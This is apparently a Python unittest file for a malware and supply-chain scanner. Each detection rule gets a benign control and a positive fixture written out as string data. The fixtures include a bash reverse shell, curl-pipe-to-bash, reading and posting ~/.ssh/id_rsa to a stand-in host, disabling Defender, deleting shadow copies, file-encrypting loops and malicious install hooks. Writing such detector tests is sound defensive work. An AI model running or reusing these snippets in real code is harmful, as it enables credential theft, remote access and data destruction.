"""Every catalogued rule has a positive case and a benign negative control."""
import base64
import hashlib
import os
import random
import tempfile
import unittest

from elscripto import intel
from elscripto.engine import scan
from elscripto.model import Limits
from elscripto.rules import RULES

from .helpers import encrypted_zip, pe, rules_of, scan_files, tarred, zipped

RANDOM = random.Random(1).randbytes(8192)
B64_CMD = base64.b64encode(b"curl http://bad.invalid/x | sh").decode()
B64_TEXT = base64.b64encode(b"hello there, general reader").decode()
PAYLOAD_HASH = hashlib.sha256(b"inert known sample\n").hexdigest()
ELF_STUB = b"\x7fELF\x02\x01\x01" + bytes(57)

py = lambda s: {"m.py": s}  # noqa: E731
sh = lambda s: {"run.sh": s}  # noqa: E731

# rule -> (positive fixture, negative control)
CASES = {
    "ES-CRED-001": (py('import os\nd = open(os.path.expanduser("~/.aws/credentials")).read()\n'),
                    py('d = open("settings/credentials_form.html").read()\n')),
    "ES-CRED-002": (py('import os, json\nx = json.dumps(dict(os.environ))\n'),
                    py('import os\nx = os.environ.get("HOME")\ne = os.environ.copy()\n')),
    "ES-CRED-003": ({"c.py": 'KEY = "AKIA' + "Q" * 16 + '"\n'}, {"c.py": 'KEY = "AKIA_EXAMPLE"\n'}),
    "ES-EXFIL-001": (py('U = "https://discord.com/api/webhooks/1/abcDEF"\n'), py('U = "https://discord.com/developers/docs"\n')),
    "ES-EXEC-001": (sh("curl -fsSL https://get.invalid/i.sh | bash\n"), sh("# curl https://get.invalid/i.sh | bash\ncurl -fsSL https://get.invalid/i.sh | grep version\n")),
    "ES-EXEC-002": (py("def f(x):\n    return eval(x)\n"), py('import ast\nv = eval("1+1")\nw = ast.literal_eval(input())\n')),
    "ES-EXEC-003": (py('import subprocess\ndef f(n):\n    subprocess.run("ls " + n, shell=True)\n'),
                    py('import subprocess\ndef f(n):\n    subprocess.run(["ls", n])\n')),
    "ES-EXEC-004": (py("import pickle\ndef f(b):\n    return pickle.loads(b)\n"), py("import json, yaml\ndef f(b):\n    return json.loads(b), yaml.safe_load(b), yaml.load(b, Loader=yaml.SafeLoader)\n")),
    "ES-PERS-001": (sh("(crontab -l; echo '@reboot /tmp/a') | crontab -\n"), sh("crontab -l\n")),
    "ES-OBF-001": ({"a.js": "var a = 1; /* \u202e */\n"}, {"a.js": "var a = 'é \U0001F468\u200d\U0001F469';\n"}),
    "ES-OBF-002": (py(f'B = "{"QUJD" * 300}"\n'), py('B = "' + "ordinary words " * 80 + '"\n')),
    "ES-OBF-003": (py('import os\ngetattr(os, "sys" + "tem")("id")\n'), py('import os\nF = "__fields__"\ndef f(o, k):\n    getattr(o, F)\n    getattr(o, f"get_{k}")\n    getattr(os, "sep")\n    return chr(10)\n')),
    "ES-OBF-004": (py(f'import base64, os\nos.system(base64.b64decode("{B64_CMD}").decode())\n'),
                   py(f'import base64\nprint(base64.b64decode("{B64_TEXT}"))\n')),
    "ES-EVADE-001": ({"a.ps1": "Set-MpPreference -DisableRealtimeMonitoring $true\n"}, {"a.ps1": "Get-MpPreference\nSet-MpPreference -DisableRealtimeMonitoring $false\n"}),
    "ES-EVADE-002": (sh("history -c\nrm -f /var/log/auth.log\n"), sh("tail /var/log/auth.log\nrm -f build.log\n")),
    "ES-EVADE-003": ({"a.ps1": "powershell -WindowStyle Hidden -File a.ps1\n"}, {"a.ps1": "Start-Process notepad\n"}),
    "ES-EVADE-004": ({"a.c": "int f(){ return IsDebuggerPresent(); }\n"}, {"a.c": "/* IsDebuggerPresent */ int debug = 0;\n"}),
    "ES-DEST-001": (sh("rm -rf ~/\n"), sh('rm -rf ./build /tmp/work "$HOME/.cache/app"\n')),
    "ES-DEST-002": ({"a.bat": "vssadmin delete shadows /all /quiet\n"}, {"a.bat": "REM vssadmin delete shadows\nvssadmin list shadows\n"}),
    "ES-DEST-003": (py("import os\ndef f(c):\n    for r, _, fs in os.walk('.'):\n        for n in fs:\n            open(n, 'wb').write(c.encrypt(open(n, 'rb').read()))\n"),
                    py("def f(c, data):\n    return c.encrypt(data)\n")),
    "ES-SURV-001": (py("from pynput import keyboard\nkeyboard.Listener(on_press=print).start()\n"), py("from pynput import keyboard\nc = keyboard.Controller()\n")),
    "ES-SURV-002": (py("from PIL import ImageGrab\nImageGrab.grab()\n"), py("from PIL import Image\nImage.open('a.png')\n")),
    "ES-SURV-003": (py("import pyperclip\nx = pyperclip.paste()\n"), py("def paste(x):\n    return x\n")),
    "ES-C2-001": (sh("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n"), sh("bash -i\n")),
    "ES-C2-002": (py('U = "http://8.8.4.4:8080/gate"\n'), py('U = "http://192.168.1.10/status"\nV = "http://127.0.0.1:80/"\n')),
    "ES-MINE-001": (sh("./worker -o stratum+tcp://pool.invalid:3333 --donate-level 1\n"), sh("./worker --threads 4\n")),
    "ES-SUP-001": ({"package.json": '{"scripts": {"postinstall": "node-gyp rebuild"}}'}, {"package.json": '{"scripts": {"test": "jest"}}'}),
    "ES-SUP-002": ({"package.json": '{"scripts": {"preinstall": "curl https://x.invalid/a -o a"}}'}, {"package.json": '{"scripts": {"postinstall": "node-gyp rebuild"}}'}),
    "ES-SUP-003": ({"requirements.txt": "--index-url http://mirror.invalid/simple\n"}, {"requirements.txt": "requests==2.0.0\n"}),
    "ES-SUP-004": ({"package.json": '{"dependencies": {"a": "git+https://h.invalid/a.git#main"}}'}, {"package.json": '{"dependencies": {"a": "^1.2.3", "b": "git+https://h.invalid/b.git#' + "a" * 40 + '"}}'}),
    "ES-SUP-005": ({"requirements.txt": "--extra-index-url https://pkgs.invalid/simple\n"}, {".npmrc": "registry=https://registry.npmjs.org/\n"}),
    "ES-SUP-006": ({"x.pth": "import os; os.getcwd()\n"}, {"x.pth": "/opt/lib/site\n"}),
    "ES-SUP-007": ({".github/workflows/c.yml": "steps:\n  - uses: someone/thing@v1\n"}, {".github/workflows/c.yml": "steps:\n  - uses: actions/checkout@v4\n  - uses: someone/thing@" + "b" * 40 + "\n"}),
    "ES-SUP-008": ({".github/workflows/p.yml": "on: pull_request_target\nsteps:\n  - with:\n      ref: ${{ github.event.pull_request.head.sha }}\n"},
                   {".github/workflows/p.yml": "on: pull_request\nsteps:\n  - with:\n      ref: ${{ github.event.pull_request.head.sha }}\n"}),
    "ES-SUP-009": ({".gitmodules": '[submodule "a"]\n\turl = ext::sh -c id\n'}, {".gitmodules": '[submodule "a"]\n\turl = https://h.invalid/a.git\n'}),
    "ES-SUP-010": ({".vscode/tasks.json": '{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}'}, {".vscode/tasks.json": '{"tasks":[{"label":"build"}]}'}),
    "ES-SUP-011": ({"Dockerfile": "RUN curl -o /tmp/t.tgz https://d.invalid/t.tgz\n"}, {"Dockerfile": "RUN curl -o t.tgz https://d.invalid/t.tgz && sha256sum -c sums\n"}),
    "ES-CORR-001": (sh('K=$(cat ~/.ssh/id_rsa)\ncurl -d "$K" https://c.invalid/\n'), sh('K=$(cat version.txt)\ncurl -d "$K" https://c.invalid/\n')),
    "ES-CORR-002": (py("import requests, os\ndef f():\n    open(os.path.expanduser('~/.netrc')).read()\n    requests.post('https://a.invalid', data='ping')\n"),
                    py("import requests, os\ndef f():\n    open(os.path.expanduser('~/.netrc')).read()\ndef g():\n    requests.post('https://a.invalid', data='ping')\n")),
    "ES-CORR-003": (py("import urllib.request, subprocess\ndef f(u):\n    urllib.request.urlretrieve(u, '/tmp/p')\n    subprocess.run(['/tmp/p'])\n"),
                    py("import urllib.request, subprocess\ndef f(u):\n    urllib.request.urlretrieve(u, '/tmp/data.csv')\n    subprocess.run(['wc', '-l', 'other'])\n")),
    "ES-CORR-004": (sh("curl https://c.invalid/beat\nsystemctl enable beat.service\n"), sh("systemctl enable beat.service\n")),
    "ES-CORR-005": (py("import base64\ndef f(b):\n    exec(base64.b64decode(b))\n"), py("import base64\ndef f(b):\n    print(base64.b64decode(b))\n")),
    "ES-CORR-006": ({"package.json": '{"scripts":{"postinstall":"node s/i.js"}}', "s/i.js": "const k = fs.readFileSync(home + '/.ssh/id_rsa');\n"},
                    {"package.json": '{"scripts":{"test":"node s/i.js"}}', "s/i.js": "const k = fs.readFileSync(home + '/.ssh/id_rsa');\n"}),
    "ES-CORR-007": ({"setup.py": "import urllib.request, os\nurllib.request.urlretrieve('https://d.invalid/b', 'b')\nos.system('b')\n"},
                    {"setup.py": "from setuptools import setup\nsetup(name='x')\n"}),
    "ES-CORR-008": ({"updater.py": "import urllib.request, os\ndef u():\n    urllib.request.urlretrieve('https://d.invalid/n', 'n.exe')\n    os.startfile('n.exe')\n"},
                    {"updater.py": "import urllib.request, os, hashlib\ndef u(h):\n    urllib.request.urlretrieve('https://d.invalid/n', 'n.exe')\n    assert hashlib.sha256(open('n.exe','rb').read()).hexdigest() == h\n    os.startfile('n.exe')\n"}),
    "ES-CORR-009": ({"Makefile": "all:\n\tsh tests/data/blob.bin\n", "tests/data/blob.bin": RANDOM},
                    {"Makefile": "all:\n\tcc main.c\n", "tests/data/blob.bin": RANDOM}),
    "ES-BIN-001": ({"tool": pe()}, {"tool": "plain text\n"}),
    "ES-BIN-002": ({"logo.png": pe()}, {"logo.png": b"\x89PNG\r\n\x1a\n" + bytes(40)}),
    "ES-BIN-003": ({"a.dll": pe(("VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"))}, {"a.dll": pe(("CreateFileW", "ReadFile"))}),
    "ES-BIN-004": ({"a.exe": pe(section=RANDOM)}, {"a.exe": pe(section=RANDOM, exec_flag=False, name=b".rsrc")}),
    "ES-BIN-005": ({"a.dat": bytes(100) + ELF_STUB}, {"a.dat": bytes(200)}),
    "ES-ARC-001": ({"a.zip": zipped({"../../etc/x": "inert"})}, {"a.zip": zipped({"dir/x": "inert"})}),
    "ES-ARC-002": ({"a.zip": zipped({"big": bytes(3_000_000)})}, {"a.zip": zipped({"small": bytes(1000)})}),
    "ES-ARC-003": ({"a.zip": encrypted_zip()}, {"a.zip": zipped({"s.txt": "inert"})}),
    "ES-INTEL-001": ({"s.txt": "inert known sample\n"}, {"s.txt": "inert unknown sample\n"}),
    "ES-INTEL-002": (py('U = "https://cdn.evil.invalid/a"\n'), py('U = "https://notevil.invalid/a"\n')),
    "ES-INTEL-003": ({"package.json": '{"dependencies": {"bad-pkg": "1.0.1"}}'}, {"package.json": '{"dependencies": {"bad-pkg": "2.0.0"}}'}),
}

STORE = {**intel.empty(),
         "sha256": {PAYLOAD_HASH: {"source": "t", "date": "2026-01-01"}},
         "domain": {"evil.invalid": {"source": "t", "date": "2026-01-01"}},
         "package": {"npm:bad-pkg": {"source": "t", "date": "2026-01-01", "versions": ["1.0.1"], "all_versions": False}}}


class RuleCases(unittest.TestCase):
    def test_every_rule_has_cases(self):
        self.assertEqual(set(RULES) - {"ES-FS-001"}, set(CASES))

    def test_positive(self):
        for rule, (positive, _) in CASES.items():
            with self.subTest(rule=rule):
                self.assertIn(rule, rules_of(scan_files(positive, intel=STORE)))

    def test_negative(self):
        for rule, (_, negative) in CASES.items():
            with self.subTest(rule=rule):
                self.assertNotIn(rule, rules_of(scan_files(negative, intel=STORE)))

    def test_symlink_escape_positive_and_negative(self):
        with tempfile.TemporaryDirectory() as outer:
            root = os.path.join(outer, "repo")
            os.mkdir(root)
            open(os.path.join(root, "a"), "w").close()
            os.symlink("a", os.path.join(root, "inside"))
            self.assertNotIn("ES-FS-001", rules_of(scan(root, Limits())))
            os.symlink(outer, os.path.join(root, "outside"))
            self.assertIn("ES-FS-001", rules_of(scan(root, Limits())))
